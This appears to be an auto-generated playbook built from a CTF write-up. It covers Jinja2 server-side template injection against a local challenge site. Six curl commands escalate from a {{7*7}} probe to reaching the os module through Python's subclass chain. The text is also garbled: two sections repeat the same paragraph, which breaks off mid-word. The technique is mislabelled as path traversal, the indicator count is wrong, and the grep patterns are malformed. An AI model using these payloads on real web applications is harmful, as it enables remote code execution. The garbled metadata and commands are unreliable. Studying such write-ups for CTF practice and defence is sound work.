# The Echo Chamber

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-209A65F684653905`
> Repository: sas-k1/ShaastraCTF-2026-Writeups
> Original path: Web/Prelims/The Echo Chamber/solution.md
> Source: https://github.com/sas-k1/ShaastraCTF-2026-Writeups/blob/c83abbd18cb25454034d07b154e9591e37d5cf9f/Web/Prelims/The%20Echo%20Chamber/solution.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

The Website has an interface that asks us to "Whisper into the void," but it rejects our input immediately when we try to type. Typing manually is impossible because the input field gets locked, and the focus is stolen. Checking the page source reveals that this behavior is caused by JavaScript, which is just a distraction meant to stop us from using the browser UI directly. So, we can use CURL to interact with the site instead of using input field in the browser. The server responds with the full HTML page. If we look closely at the response, we can see our input reflected inside the tag. Because the raw HTML output is large and difficult to read, we will use grep for the remaining steps to extract only the content inside the output div this returns 49 in the output div confirming the use of python Jinja2 template engine. we can try using standard payloads to check for exploits now. thi

## Concept

The Website has an interface that asks us to "Whisper into the void," but it rejects our input immediately when we try to type. Typing manually is impossible because the input field gets locked, and the focus is stolen. Checking the page source reveals that this behavior is caused by JavaScript, which is just a distraction meant to stop us from using the browser UI directly. So, we can use CURL to interact with the site instead of using input field in the browser. The server responds with the full HTML page. If we look closely at the response, we can see our input reflected inside the tag. Because the raw HTML output is large and difficult to read, we will use grep for the remaining steps to extract only the content inside the output div this returns 49 in the output div confirming the use of python Jinja2 template engine. we can try using standard payloads to check for exploits now. thi

## Objective

Reproduce the documented solution for The Echo Chamber and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
curl -s -X POST 'http://127.0.0.1:1337/submit' --data-urlencode 'message=Hello'
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl -s -X POST 'http://127.0.0.1:1337/submit' --data-urlencode 'message={{ 7 * 7 }}' | tr -d '\n' | grep -oP '(?).*?(?=)' | sed -e 's/^[ \t]*//' -e 's/[ \t]*$//'
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
curl -s -X POST 'http://127.0.0.1:1337/submit' --data-urlencode 'message={{ config }}' | tr -d '\n' | grep -oP '(?).*?(?=)' | sed -e 's/^[ \t]*//' -e 's/[ \t]*$//'
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
curl -s -X POST 'http://127.0.0.1:1337/submit' --data-urlencode "message={{ __builtins__['__import__'] }}" | tr -d '\n' | grep -oP '(?).*?(?=)' | sed -e 's/^[ \t]*//' -e 's/[ \t]*$//'
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
curl -s -X POST 'http://127.0.0.1:1337/submit' --data-urlencode 'message={{ "".__class__.__base__.__subclasses__()[207].__name__ }}' | tr -d '\n' | grep -oP '(?).*?(?=)' | sed -e 's/^[ \t]*//' -e 's/[ \t]*$//'
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
curl -s -X POST 'http://127.0.0.1:1337/submit' --data-urlencode "message={{ ''.__class__.__base__.__subclasses__()[207].__init__.__globals__['os'] }}" | tr -d '\n' | grep -oP '(?).*?(?=)' | sed -e 's/^[ \t]*//' -e 's/[ \t]*$//'
```

## Source

- Repository: `sas-k1/ShaastraCTF-2026-Writeups`
- Path: `Web/Prelims/The Echo Chamber/solution.md`
- Commit: `c83abbd18cb25454034d07b154e9591e37d5cf9f`
- URL: https://github.com/sas-k1/ShaastraCTF-2026-Writeups/blob/c83abbd18cb25454034d07b154e9591e37d5cf9f/Web/Prelims/The%20Echo%20Chamber/solution.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
